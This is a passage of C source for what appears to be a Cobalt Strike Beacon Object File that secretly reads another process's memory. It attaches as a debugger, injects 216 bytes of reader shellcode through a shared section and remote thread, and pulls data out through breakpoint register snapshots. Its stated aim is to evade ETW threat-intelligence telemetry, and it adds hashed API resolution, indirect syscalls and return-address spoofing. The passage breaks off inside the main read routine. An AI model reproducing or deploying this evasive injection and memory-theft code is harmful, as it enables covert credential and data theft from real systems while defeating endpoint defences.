/*
 * dbg-event-read -- Debug exception CONTEXT delivery as ETW-TI-free
 *                   data exfiltration channel.
 *
 * Novel primitive chain (2 undocumented behaviors):
 *
 *   1. When a thread hits an INT3 breakpoint, the kernel captures the
 *      full register state into a KTRAP_FRAME.  DbgkForwardException
 *      builds a DBGKM_APIMSG containing the CONTEXT (all GPRs +
 *      XMM0-XMM15) from the kernel trap frame into the debug event
 *      message.  This path does NOT go through MmCopyVirtualMemory
 *      or any ETW-TI instrumented function, so NO READVM_REMOTE
 *      event fires.
 *
 *   2. When NtDebugContinue is called with DBG_CONTINUE after
 *      EXCEPTION_BREAKPOINT, the thread resumes at the instruction
 *      after INT3 without any SetThreadContext call, so no
 *      EtwTiLogSetContextThread fires.
 *
 * Combined chain: deploy a small reader shellcode via shared section.
 * The shellcode executes a loop: each iteration loads 368 bytes from
 * the target address (14 GPRs x 8 bytes + 16 XMM registers x 16
 * bytes) into registers, then executes INT3.  The debugger receives
 * the CONTEXT via NtWaitForDebugEvent, extracts 368 bytes from
 * register fields, calls NtDebugContinue to resume.  Repeats until
 * all data is exfiltrated.  The entire data flow generates zero
 * READVM_REMOTE events.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue).  NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.
 *
 * Args (operator):
 *   1. int (DWORD): target PID
 *   2. int (DWORD): source address low 32 bits
 *   3. int (DWORD): source address high 32 bits
 *   4. int (DWORD): byte count to read
 *
 * x64 only.  Win10 1809+ / Win11.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* Verbose-guarded error format. */
#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll syscall stubs */
#define H_NtCreateDebugObject           0x4b11f539u
#define H_NtDebugActiveProcess          0x807b00a9u
#define H_NtWaitForDebugEvent           0x3f635bacu
#define H_NtDebugContinue               0x9a696173u
#define H_NtSetInformationDebugObject   0x8ed03f17u
#define H_NtRemoveProcessDebug          0x2629b3bbu
#define H_NtOpenProcess                 0x5003c058u
#define H_NtCreateThreadEx              0xcb0c2130u
#define H_NtTerminateThread             0xac3c9dc8u
#define H_NtGetContextThread            0x9e0e1a44u
#define H_NtAllocateVirtualMemory       0x6793c34cu
#define H_NtFreeVirtualMemory           0x471aa7e9u

/* ntdll.dll heap */
#define H_RtlAllocateHeap               0xc0b381dau
#define H_RtlFreeHeap                   0x70ba71d7u

/* kernelbase.dll */
#define H_GetProcessHeap                0xc6580d02u

/* ======================================================================
 * NT type definitions (locally defined to avoid SDK dependency)
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s)   ((NTSTATUS)(s) >= 0)
#endif

#define DE_STATUS_PENDING    ((NTSTATUS)0x00000103L)

/* Access masks */
#define DE_DEBUG_ALL_ACCESS             0x001Fu
#define DE_PROCESS_SUSPEND_RESUME       0x0800u
#define DE_PROCESS_CREATE_THREAD        0x0002u
#define DE_PROCESS_QUERY_INFORMATION    0x0400u
#define DE_PROCESS_VM_OPERATION         0x0008u
#define DE_PROCESS_VM_WRITE             0x0020u
#define DE_PROCESS_VM_READ              0x0010u
#define DE_THREAD_ALL_ACCESS            0x001FFFFFu
#define DE_THREAD_SUSPEND_RESUME        0x0002u
#define DE_THREAD_GET_CONTEXT           0x0008u
#define DE_SECTION_ALL_ACCESS           0x000F001Fu

/* Page protection */
#define DE_PAGE_READWRITE               0x04u
#define DE_PAGE_EXECUTE_READ            0x20u
#define DE_PAGE_EXECUTE_READWRITE       0x40u

/* Section */
#define DE_SEC_COMMIT                   0x08000000u

/* Memory allocation */
#define DE_MEM_COMMIT                   0x00001000u
#define DE_MEM_RESERVE                  0x00002000u
#define DE_MEM_RELEASE                  0x00008000u

/* Debug continue status */
#define DE_DBG_CONTINUE                 ((NTSTATUS)0x00010001L)
#define DE_DBG_EXCEPTION_NOT_HANDLED    ((NTSTATUS)0x80010001L)

/* Debug event codes (DBGUI_WAIT_STATE_CHANGE.NewState) */
#define DE_DbgIdle                     0
#define DE_DbgReplyPending             1
#define DE_DbgCreateThreadStateChange  2
#define DE_DbgCreateProcessStateChange 3
#define DE_DbgExitThreadStateChange    4
#define DE_DbgExitProcessStateChange   5
#define DE_DbgExceptionStateChange     6
#define DE_DbgBreakpointStateChange    7
#define DE_DbgSingleStepStateChange    8
#define DE_DbgLoadDllStateChange       9
#define DE_DbgUnloadDllStateChange     10

/* Exception codes */
#define DE_STATUS_BREAKPOINT           ((NTSTATUS)0x80000003L)

/* NtCreateDebugObject flags */
#define DE_DEBUG_KILL_ON_CLOSE         0x01u

/* DebugObjectInformationClass for NtSetInformationDebugObject */
#define DE_DebugObjectKillProcessOnExitInformation 1

typedef struct _DE_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} DE_UNICODE_STRING;

typedef struct _DE_OBJECT_ATTRIBUTES {
    ULONG              Length;
    HANDLE             RootDirectory;
    DE_UNICODE_STRING *ObjectName;
    ULONG              Attributes;
    PVOID              SecurityDescriptor;
    PVOID              SecurityQualityOfService;
} DE_OBJECT_ATTRIBUTES;

typedef struct _DE_CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} DE_CLIENT_ID;

/* EXCEPTION_RECORD (simplified for x64) */
typedef struct _DE_EXCEPTION_RECORD {
    NTSTATUS ExceptionCode;
    ULONG    ExceptionFlags;
    PVOID    ExceptionRecord;  /* struct _EXCEPTION_RECORD* */
    PVOID    ExceptionAddress;
    ULONG    NumberParameters;
    ULONG_PTR ExceptionInformation[15];
} DE_EXCEPTION_RECORD;

/* DBGKM_EXCEPTION */
typedef struct _DE_DBGKM_EXCEPTION {
    DE_EXCEPTION_RECORD ExceptionRecord;
    ULONG               FirstChance;
} DE_DBGKM_EXCEPTION;

/* DBGKM_CREATE_THREAD */
typedef struct _DE_DBGKM_CREATE_THREAD {
    ULONG SubSystemKey;
    PVOID StartAddress;
} DE_DBGKM_CREATE_THREAD;

/* DBGKM_CREATE_PROCESS */
typedef struct _DE_DBGKM_CREATE_PROCESS {
    ULONG  SubSystemKey;
    HANDLE FileHandle;
    PVOID  BaseOfImage;
    ULONG  DebugInfoFileOffset;
    ULONG  DebugInfoSize;
    DE_DBGKM_CREATE_THREAD InitialThread;
} DE_DBGKM_CREATE_PROCESS;

/* DBGKM_EXIT_THREAD / EXIT_PROCESS */
typedef struct _DE_DBGKM_EXIT {
    NTSTATUS ExitStatus;
} DE_DBGKM_EXIT;

/* DBGKM_LOAD_DLL */
typedef struct _DE_DBGKM_LOAD_DLL {
    HANDLE  FileHandle;
    PVOID   BaseOfDll;
    ULONG   DebugInfoFileOffset;
    ULONG   DebugInfoSize;
    PVOID   NamePointer;
} DE_DBGKM_LOAD_DLL;

/* DBGKM_UNLOAD_DLL */
typedef struct _DE_DBGKM_UNLOAD_DLL {
    PVOID BaseAddress;
} DE_DBGKM_UNLOAD_DLL;

/* DBGUI_WAIT_STATE_CHANGE - the structure returned by NtWaitForDebugEvent.
 * Layout verified against phnt and reactos. */
typedef struct _DE_DBGUI_WAIT_STATE_CHANGE {
    ULONG        NewState;    /* DBG_STATE */
    DE_CLIENT_ID AppClientId;
    union {
        DE_DBGKM_EXCEPTION      Exception;
        DE_DBGKM_CREATE_THREAD  CreateThread;
        DE_DBGKM_CREATE_PROCESS CreateProcessInfo;
        DE_DBGKM_EXIT           ExitThread;
        DE_DBGKM_EXIT           ExitProcess;
        DE_DBGKM_LOAD_DLL       LoadDll;
        DE_DBGKM_UNLOAD_DLL     UnloadDll;
    } StateInfo;
} DE_DBGUI_WAIT_STATE_CHANGE;

/* M128A for XMM register storage in CONTEXT */
typedef struct _DE_M128A {
    ULONGLONG Low;
    LONGLONG  High;
} DE_M128A;

/* XMM_SAVE_AREA32 - FXSAVE layout */
typedef struct _DE_XMM_SAVE_AREA32 {
    WORD   ControlWord;
    WORD   StatusWord;
    BYTE   TagWord;
    BYTE   Reserved1;
    WORD   ErrorOpcode;
    DWORD  ErrorOffset;
    WORD   ErrorSelector;
    WORD   Reserved2;
    DWORD  DataOffset;
    WORD   DataSelector;
    WORD   Reserved3;
    DWORD  MxCsr;
    DWORD  MxCsr_Mask;
    DE_M128A FloatRegisters[8];
    DE_M128A XmmRegisters[16];
    BYTE   Reserved4[96];
} DE_XMM_SAVE_AREA32;

/* CONTEXT (x64) - 1232 bytes.
 * We only need the integer register and XMM fields. */
typedef struct DECLSPEC_ALIGN(16) _DE_CONTEXT {
    DWORD64 P1Home;
    DWORD64 P2Home;
    DWORD64 P3Home;
    DWORD64 P4Home;
    DWORD64 P5Home;
    DWORD64 P6Home;
    DWORD   ContextFlags;
    DWORD   MxCsr;
    WORD    SegCs;
    WORD    SegDs;
    WORD    SegEs;
    WORD    SegFs;
    WORD    SegGs;
    WORD    SegSs;
    DWORD   EFlags;
    DWORD64 Dr0;
    DWORD64 Dr1;
    DWORD64 Dr2;
    DWORD64 Dr3;
    DWORD64 Dr6;
    DWORD64 Dr7;
    DWORD64 Rax;
    DWORD64 Rcx;
    DWORD64 Rdx;
    DWORD64 Rbx;
    DWORD64 Rsp;
    DWORD64 Rbp;
    DWORD64 Rsi;
    DWORD64 Rdi;
    DWORD64 R8;
    DWORD64 R9;
    DWORD64 R10;
    DWORD64 R11;
    DWORD64 R12;
    DWORD64 R13;
    DWORD64 R14;
    DWORD64 R15;
    DWORD64 Rip;
    union {
        DE_XMM_SAVE_AREA32 FltSave;
        struct {
            DE_M128A Header[2];
            DE_M128A Legacy[8];
            DE_M128A Xmm0;
            DE_M128A Xmm1;
            DE_M128A Xmm2;
            DE_M128A Xmm3;
            DE_M128A Xmm4;
            DE_M128A Xmm5;
            DE_M128A Xmm6;
            DE_M128A Xmm7;
            DE_M128A Xmm8;
            DE_M128A Xmm9;
            DE_M128A Xmm10;
            DE_M128A Xmm11;
            DE_M128A Xmm12;
            DE_M128A Xmm13;
            DE_M128A Xmm14;
            DE_M128A Xmm15;
        } s;
    } u;
    DE_M128A VectorRegister[26];
    DWORD64 VectorControl;
    DWORD64 DebugControl;
    DWORD64 LastBranchToRip;
    DWORD64 LastBranchFromRip;
    DWORD64 LastExceptionToRip;
    DWORD64 LastExceptionFromRip;
} DE_CONTEXT;

/* ======================================================================
 * Function pointer typedefs (ntdll heap + kernelbase)
 * ====================================================================== */

typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Resolved API table
 * ====================================================================== */

static struct {
    FN_GetProcessHeap   pGetProcessHeap;
    FN_RtlAllocateHeap  pRtlAllocateHeap;
    FN_RtlFreeHeap      pRtlFreeHeap;
} g_api;

/* cli4bofs EAX zeroing */
static volatile int g_init = 1;

/* ======================================================================
 * Syscall entries
 * ====================================================================== */

static SC_ENTRY sc_dbg_create;     /* NtCreateDebugObject */
static SC_ENTRY sc_dbg_attach;     /* NtDebugActiveProcess */
static SC_ENTRY sc_dbg_wait;       /* NtWaitForDebugEvent */
static SC_ENTRY sc_dbg_continue;   /* NtDebugContinue */
static SC_ENTRY sc_dbg_setinfo;    /* NtSetInformationDebugObject */
static SC_ENTRY sc_dbg_remove;     /* NtRemoveProcessDebug */
static SC_ENTRY sc_open_proc;      /* NtOpenProcess */
static SC_ENTRY sc_create_sec;     /* NtCreateSection */
static SC_ENTRY sc_map_view;       /* NtMapViewOfSection */
static SC_ENTRY sc_unmap_view;     /* NtUnmapViewOfSection */
static SC_ENTRY sc_create_thread;  /* NtCreateThreadEx */
static SC_ENTRY sc_term_thread;    /* NtTerminateThread */
static SC_ENTRY sc_get_ctx;        /* NtGetContextThread */
static SC_ENTRY sc_close;          /* NtClose */

/* ======================================================================
 * Helpers
 * ====================================================================== */

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * Reader shellcode (x64, position-independent, embedded as byte array)
 *
 * The shellcode performs an infinite loop:
 *   1. Load 14 GPRs (rax,rbx,rcx,rdx,rsi,rdi,r8-r15) from [rbp]
 *   2. Load 16 XMM registers (xmm0-xmm15) from [rbp+0x70]
 *   3. INT3 (delivers CONTEXT to debugger)
 *   4. Advance rbp by CHUNK_SIZE (0x170 = 368)
 *   5. Goto 1
 *
 * RBP = source address (patched at offset 2 before deployment).
 * RSP must remain valid (not loaded with data).
 *
 * Per-chunk data layout in source memory:
 *   [rbp+0x00..0x6F] -> rax,rbx,rcx,rdx,rsi,rdi,r8-r15 (14 x 8 = 112)
 *   [rbp+0x70..0x16F] -> xmm0-xmm15 (16 x 16 = 256)
 *   Total: 368 bytes per INT3
 * ====================================================================== */

#define CHUNK_SIZE 0x170u   /* 368 bytes per debug event */
#define SC_SRC_OFFSET 2     /* offset of imm64 source addr in shellcode */

/*
 * Assembled shellcode bytes:
 *
 * [0]   48 BD XX XX XX XX XX XX XX XX  mov rbp, imm64
 * [10]  48 8B 45 00                    mov rax, [rbp+0x00]
 * [14]  48 8B 5D 08                    mov rbx, [rbp+0x08]
 * [18]  48 8B 4D 10                    mov rcx, [rbp+0x10]
 * [22]  48 8B 55 18                    mov rdx, [rbp+0x18]
 * [26]  48 8B 75 20                    mov rsi, [rbp+0x20]
 * [30]  48 8B 7D 28                    mov rdi, [rbp+0x28]
 * [34]  4C 8B 45 30                    mov r8, [rbp+0x30]
 * [38]  4C 8B 4D 38                    mov r9, [rbp+0x38]
 * [42]  4C 8B 55 40                    mov r10, [rbp+0x40]
 * [46]  4C 8B 5D 48                    mov r11, [rbp+0x48]
 * [50]  4C 8B 65 50                    mov r12, [rbp+0x50]
 * [54]  4C 8B 6D 58                    mov r13, [rbp+0x58]
 * [58]  4C 8B 75 60                    mov r14, [rbp+0x60]
 * [62]  4C 8B 7D 68                    mov r15, [rbp+0x68]
 * [66]  F3 0F 6F 45 70                movdqu xmm0, [rbp+0x70]
 * [71]  F3 0F 6F 8D 80 00 00 00      movdqu xmm1, [rbp+0x80]
 * [79]  F3 0F 6F 95 90 00 00 00      movdqu xmm2, [rbp+0x90]
 * [87]  F3 0F 6F 9D A0 00 00 00      movdqu xmm3, [rbp+0xA0]
 * [95]  F3 0F 6F A5 B0 00 00 00      movdqu xmm4, [rbp+0xB0]
 * [103] F3 0F 6F AD C0 00 00 00      movdqu xmm5, [rbp+0xC0]
 * [111] F3 0F 6F B5 D0 00 00 00      movdqu xmm6, [rbp+0xD0]
 * [119] F3 0F 6F BD E0 00 00 00      movdqu xmm7, [rbp+0xE0]
 * [127] F3 44 0F 6F 85 F0 00 00 00   movdqu xmm8, [rbp+0xF0]
 * [136] F3 44 0F 6F 8D 00 01 00 00   movdqu xmm9, [rbp+0x100]
 * [145] F3 44 0F 6F 95 10 01 00 00   movdqu xmm10, [rbp+0x110]
 * [154] F3 44 0F 6F 9D 20 01 00 00   movdqu xmm11, [rbp+0x120]
 * [163] F3 44 0F 6F A5 30 01 00 00   movdqu xmm12, [rbp+0x130]
 * [172] F3 44 0F 6F AD 40 01 00 00   movdqu xmm13, [rbp+0x140]
 * [181] F3 44 0F 6F B5 50 01 00 00   movdqu xmm14, [rbp+0x150]
 * [190] F3 44 0F 6F BD 60 01 00 00   movdqu xmm15, [rbp+0x160]
 * [199] CC                            int 3
 * [200] 48 81 C5 70 01 00 00         add rbp, 0x170
 * [207] E9 36 FF FF FF               jmp [10]  (10 - 212 = -202)
 * [212] 48 31 C0                     xor rax, rax
 * [215] C3                           ret
 *
 * Total: 216 bytes
 */

static const BYTE g_reader_sc[] = {
    /* mov rbp, imm64 (placeholder 0x4141414141414141) */
    0x48, 0xBD, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41,
    /* GPR loads from [rbp+offset] */
    0x48, 0x8B, 0x45, 0x00,  /* mov rax, [rbp+0x00] */
    0x48, 0x8B, 0x5D, 0x08,  /* mov rbx, [rbp+0x08] */
    0x48, 0x8B, 0x4D, 0x10,  /* mov rcx, [rbp+0x10] */
    0x48, 0x8B, 0x55, 0x18,  /* mov rdx, [rbp+0x18] */
    0x48, 0x8B, 0x75, 0x20,  /* mov rsi, [rbp+0x20] */
    0x48, 0x8B, 0x7D, 0x28,  /* mov rdi, [rbp+0x28] */
    0x4C, 0x8B, 0x45, 0x30,  /* mov r8,  [rbp+0x30] */
    0x4C, 0x8B, 0x4D, 0x38,  /* mov r9,  [rbp+0x38] */
    0x4C, 0x8B, 0x55, 0x40,  /* mov r10, [rbp+0x40] */
    0x4C, 0x8B, 0x5D, 0x48,  /* mov r11, [rbp+0x48] */
    0x4C, 0x8B, 0x65, 0x50,  /* mov r12, [rbp+0x50] */
    0x4C, 0x8B, 0x6D, 0x58,  /* mov r13, [rbp+0x58] */
    0x4C, 0x8B, 0x75, 0x60,  /* mov r14, [rbp+0x60] */
    0x4C, 0x8B, 0x7D, 0x68,  /* mov r15, [rbp+0x68] */
    /* XMM loads from [rbp+offset] */
    0xF3, 0x0F, 0x6F, 0x45, 0x70,                          /* xmm0  [+0x70]  */
    0xF3, 0x0F, 0x6F, 0x8D, 0x80, 0x00, 0x00, 0x00,       /* xmm1  [+0x80]  */
    0xF3, 0x0F, 0x6F, 0x95, 0x90, 0x00, 0x00, 0x00,       /* xmm2  [+0x90]  */
    0xF3, 0x0F, 0x6F, 0x9D, 0xA0, 0x00, 0x00, 0x00,       /* xmm3  [+0xA0]  */
    0xF3, 0x0F, 0x6F, 0xA5, 0xB0, 0x00, 0x00, 0x00,       /* xmm4  [+0xB0]  */
    0xF3, 0x0F, 0x6F, 0xAD, 0xC0, 0x00, 0x00, 0x00,       /* xmm5  [+0xC0]  */
    0xF3, 0x0F, 0x6F, 0xB5, 0xD0, 0x00, 0x00, 0x00,       /* xmm6  [+0xD0]  */
    0xF3, 0x0F, 0x6F, 0xBD, 0xE0, 0x00, 0x00, 0x00,       /* xmm7  [+0xE0]  */
    0xF3, 0x44, 0x0F, 0x6F, 0x85, 0xF0, 0x00, 0x00, 0x00, /* xmm8  [+0xF0]  */
    0xF3, 0x44, 0x0F, 0x6F, 0x8D, 0x00, 0x01, 0x00, 0x00, /* xmm9  [+0x100] */
    0xF3, 0x44, 0x0F, 0x6F, 0x95, 0x10, 0x01, 0x00, 0x00, /* xmm10 [+0x110] */
    0xF3, 0x44, 0x0F, 0x6F, 0x9D, 0x20, 0x01, 0x00, 0x00, /* xmm11 [+0x120] */
    0xF3, 0x44, 0x0F, 0x6F, 0xA5, 0x30, 0x01, 0x00, 0x00, /* xmm12 [+0x130] */
    0xF3, 0x44, 0x0F, 0x6F, 0xAD, 0x40, 0x01, 0x00, 0x00, /* xmm13 [+0x140] */
    0xF3, 0x44, 0x0F, 0x6F, 0xB5, 0x50, 0x01, 0x00, 0x00, /* xmm14 [+0x150] */
    0xF3, 0x44, 0x0F, 0x6F, 0xBD, 0x60, 0x01, 0x00, 0x00, /* xmm15 [+0x160] */
    /* INT3 */
    0xCC,
    /* add rbp, 0x170 */
    0x48, 0x81, 0xC5, 0x70, 0x01, 0x00, 0x00,
    /* jmp loop_start (rel32 = -202) */
    0xE9, 0x36, 0xFF, 0xFF, 0xFF,
    /* safety: xor rax,rax; ret */
    0x48, 0x31, 0xC0,
    0xC3
};

#define READER_SC_SIZE (sizeof(g_reader_sc))  /* 216 bytes */

/* Section size: round shellcode up to page boundary */
#define SECTION_SIZE 0x1000u

/* Max data size: 16 MB safety cap */
#define MAX_READ_SIZE (16u * 1024u * 1024u)

/* ======================================================================
 * resolve_all -- resolve every API we need.
 * ====================================================================== */

static int resolve_all(PVOID ntdll, PVOID kb)
{
    if (!sc_resolve(ntdll, H_NtCreateDebugObject, &sc_dbg_create))   return 0;
    if (!sc_resolve(ntdll, H_NtDebugActiveProcess, &sc_dbg_attach))  return 0;
    if (!sc_resolve(ntdll, H_NtWaitForDebugEvent, &sc_dbg_wait))     return 0;
    if (!sc_resolve(ntdll, H_NtDebugContinue, &sc_dbg_continue))     return 0;
    if (!sc_resolve(ntdll, H_NtSetInformationDebugObject, &sc_dbg_setinfo)) return 0;
    if (!sc_resolve(ntdll, H_NtRemoveProcessDebug, &sc_dbg_remove))  return 0;
    if (!sc_resolve(ntdll, H_NtOpenProcess, &sc_open_proc))          return 0;
    if (!sc_resolve(ntdll, H_NtCreateSection, &sc_create_sec))       return 0;
    if (!sc_resolve(ntdll, H_NtMapViewOfSection, &sc_map_view))      return 0;
    if (!sc_resolve(ntdll, H_NtUnmapViewOfSection, &sc_unmap_view))  return 0;
    if (!sc_resolve(ntdll, H_NtCreateThreadEx, &sc_create_thread))   return 0;
    if (!sc_resolve(ntdll, H_NtTerminateThread, &sc_term_thread))    return 0;
    if (!sc_resolve(ntdll, H_NtGetContextThread, &sc_get_ctx))      return 0;
    if (!sc_resolve(ntdll, H_NtClose, &sc_close))                    return 0;

    if (!sc_init_gadget(ntdll)) return 0;
    init_spoof(sc_close.fn_addr);

    /* Heap APIs for output buffer allocation */
    g_api.pGetProcessHeap = (FN_GetProcessHeap)
        resolve_export(kb, H_GetProcessHeap);
    g_api.pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    g_api.pRtlFreeHeap = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    if (!g_api.pGetProcessHeap || !g_api.pRtlAllocateHeap ||
        !g_api.pRtlFreeHeap)
        return 0;

    return 1;
}

/* ======================================================================
 * extract_chunk -- extract 368 bytes from CONTEXT register fields.
 *
 * Layout matches the shellcode load order:
 *   [0x00..0x6F] = rax,rbx,rcx,rdx,rsi,rdi,r8-r15 (14 x 8 = 112)
 *   [0x70..0x16F] = xmm0-xmm15 (16 x 16 = 256)
 * ====================================================================== */

static void extract_chunk(const DE_CONTEXT *ctx, BYTE *out)
{
    /* GPRs: 14 registers, 8 bytes each = 112 bytes */
    *(DWORD64 *)(out + 0x00) = ctx->Rax;
    *(DWORD64 *)(out + 0x08) = ctx->Rbx;
    *(DWORD64 *)(out + 0x10) = ctx->Rcx;
    *(DWORD64 *)(out + 0x18) = ctx->Rdx;
    *(DWORD64 *)(out + 0x20) = ctx->Rsi;
    *(DWORD64 *)(out + 0x28) = ctx->Rdi;
    *(DWORD64 *)(out + 0x30) = ctx->R8;
    *(DWORD64 *)(out + 0x38) = ctx->R9;
    *(DWORD64 *)(out + 0x40) = ctx->R10;
    *(DWORD64 *)(out + 0x48) = ctx->R11;
    *(DWORD64 *)(out + 0x50) = ctx->R12;
    *(DWORD64 *)(out + 0x58) = ctx->R13;
    *(DWORD64 *)(out + 0x60) = ctx->R14;
    *(DWORD64 *)(out + 0x68) = ctx->R15;

    /* XMM registers: 16 registers, 16 bytes each = 256 bytes.
     * Stored in CONTEXT.FltSave.XmmRegisters[0..15] which are
     * DE_M128A (Low:ULONGLONG, High:LONGLONG). */
    bof_cpy((volatile BYTE *)(out + 0x70),
            (const BYTE *)&ctx->u.FltSave.XmmRegisters[0],
            16u * sizeof(DE_M128A));
}

/* ======================================================================
 * do_read -- the core primitive.
 *
 * 1. Open target process
 * 2. Create debug object + attach debugger
 * 3. Drain initial debug events
 * 4. Create shared section, map local (RW) + remote (RX)
 * 5. Write patched reader shellcode to local mapping
 * 6. Create remote thread at remote mapping
 * 7. Debug event collection loop: wait -> extract CONTEXT -> continue
 * 8. Cleanup: terminate thread, detach, unmap, close handles
 * ====================================================================== */

static int do_read(DWORD target_pid, DWORD64 src_addr, DWORD byte_count)
{
    NTSTATUS    st;
    HANDLE      hDbg       = NULL;
    HANDLE      hProc      = NULL;
    HANDLE      hSection   = NULL;
    HANDLE      hThread    = NULL;
    PVOID       local_map  = NULL;
    PVOID       remote_map = NULL;
    BYTE       *out_buf    = NULL;
    DE_CONTEXT *ctx_buf    = NULL;
    DWORD       collected  = 0;
    DWORD       chunks_needed;
    DWORD       chunk_idx;

    DE_OBJECT_ATTRIBUTES oa;
    DE_CLIENT_ID cid;

    LARGE_INTEGER sec_size;
    SIZE_T        view_size;

    DE_DBGUI_WAIT_STATE_CHANGE wsc;
    LARGE_INTEGER timeout;

    int          initial_bp_seen = 0;
    int          sc_thread_seen  = 0;

    /* ---- Open target process ---- */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)target_pid;

    st = ISYSCALL4(&sc_open_proc,
        &hProc,
        (ULONG_PTR)(DE_PROCESS_SUSPEND_RESUME | DE_PROCESS_CREATE_THREAD |
                     DE_PROCESS_VM_OPERATION | DE_PROCESS_QUERY_INFORMATION),
        &oa, &cid);
    if (!NT_SUCCESS(st) || !hProc) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e1", "open 0x%08x"), (unsigned)st);
        return 0;
    }

    /* ---- Create debug object ---- */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    st = ISYSCALL4(&sc_dbg_create,
        &hDbg,
        (ULONG_PTR)DE_DEBUG_ALL_ACCESS,
        &oa,
        (ULONG_PTR)DE_DEBUG_KILL_ON_CLOSE);
    if (!NT_SUCCESS(st) || !hDbg) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e2", "dbg 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Attach debugger to target ---- */
    st = ISYSCALL2(&sc_dbg_attach, hProc, hDbg);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e3", "attach 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Drain initial debug events ----
     * Process attachment generates: CREATE_PROCESS, LOAD_DLL (per module),
     * and an initial EXCEPTION_BREAKPOINT.  We must handle all of these
     * before the target resumes normally. */
    timeout.QuadPart = -50000000LL; /* 5 second timeout */

    for (;;) {
        bof_zero((volatile BYTE *)&wsc, sizeof(wsc));
        st = ISYSCALL3(&sc_dbg_wait, hDbg, &wsc, &timeout);
        if (!NT_SUCCESS(st)) {
            if (st == DE_STATUS_PENDING) break;
            BeaconPrintf(CALLBACK_ERROR, EFMT("e4", "drain 0x%08x"), (unsigned)st);
            goto cleanup;
        }

        /* Close file handles from LOAD_DLL and CREATE_PROCESS events
         * to prevent handle leaks. */
        if (wsc.NewState == DE_DbgCreateProcessStateChange) {
            if (wsc.StateInfo.CreateProcessInfo.FileHandle)
                ISYSCALL1(&sc_close, wsc.StateInfo.CreateProcessInfo.FileHandle);
        } else if (wsc.NewState == DE_DbgLoadDllStateChange) {
            if (wsc.StateInfo.LoadDll.FileHandle)
                ISYSCALL1(&sc_close, wsc.StateInfo.LoadDll.FileHandle);
        }

        /* Check for initial breakpoint */
        if (wsc.NewState == DE_DbgExceptionStateChange ||
            wsc.NewState == DE_DbgBreakpointStateChange) {
            if (wsc.StateInfo.Exception.ExceptionRecord.ExceptionCode
                    == DE_STATUS_BREAKPOINT) {
                initial_bp_seen = 1;
            }
        }

        /* Continue the event */
        st = ISYSCALL3(&sc_dbg_continue,
            hDbg, &wsc.AppClientId, (ULONG_PTR)DE_DBG_CONTINUE);
        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR,
                         EFMT("e5", "cont 0x%08x"), (unsigned)st);
            goto cleanup;
        }

        if (initial_bp_seen) break;
    }

    /* ---- Create shared section ----
     * MaximumSize = one page (enough for shellcode).
     * Section protection: PAGE_EXECUTE_READWRITE to allow both
     * RW (local) and RX (remote) views.  W^X is maintained because
     * no single view is both writable and executable. */
    sec_size.QuadPart = (LONGLONG)SECTION_SIZE;
    st = ISYSCALL7(&sc_create_sec,
        &hSection,
        (ULONG_PTR)DE_SECTION_ALL_ACCESS,
        (ULONG_PTR)0,                   /* ObjectAttributes */
        &sec_size,
        (ULONG_PTR)DE_PAGE_EXECUTE_READWRITE,
        (ULONG_PTR)DE_SEC_COMMIT,
        (ULONG_PTR)0);                  /* FileHandle = NULL (pagefile) */
    if (!NT_SUCCESS(st) || !hSection) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e6", "sec 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Map local view (RW) ---- */
    local_map = NULL;
    view_size = 0;
    st = ISYSCALL10(&sc_map_view,
        hSection,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1), /* NtCurrentProcess() */
        &local_map,
        (ULONG_PTR)0, (ULONG_PTR)0,       /* ZeroBits, CommitSize */
        (ULONG_PTR)0,                      /* SectionOffset */
        &view_size,
        (ULONG_PTR)2,                      /* ViewUnmap */
        (ULONG_PTR)0,                      /* AllocationType */
        (ULONG_PTR)DE_PAGE_READWRITE);
    if (!NT_SUCCESS(st) || !local_map) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e7", "map_l 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Write shellcode to local mapping ----
     * Copy template shellcode, then patch the source address at offset 2. */
